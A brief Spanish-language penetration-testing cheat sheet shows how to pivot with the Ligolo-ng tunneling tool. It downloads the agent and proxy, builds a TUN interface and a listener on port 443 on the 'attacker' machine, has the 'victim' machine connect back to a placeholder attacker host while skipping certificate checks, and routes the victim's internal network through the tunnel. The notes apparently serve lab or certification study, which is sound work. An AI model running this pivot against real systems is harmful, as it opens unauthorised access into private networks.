# Ligolo

## Máquina atacante

### Requisitos:

```shell
sudo wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz
```

```shell
sudo wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
```

```shell
tar -xvf ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz
```

```shell
tar -xvf ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
```

```shell
sudo mv proxy lin-proxy
```

```shell
sudo mv agent lin-agent
```

### Configuración del tunel

```shell
sudo ip tuntap add user cibaism mode tun ligolo
```

```shell
sudo ip link set ligolo up
```

```shell
sudo ip addr show ligolo
```

```shell
./lin-proxy -selfcert -laddr 0.0.0.0:443
```

## Máquina víctima

```shell
./lin-agent -connect <lhost>:443 -ignore-cert
```

## Máquina atacante

```shell
sudo ip route add <rango de red a tunelar>/24 dev ligolo
```

```shell
session
1
```

```
start
```
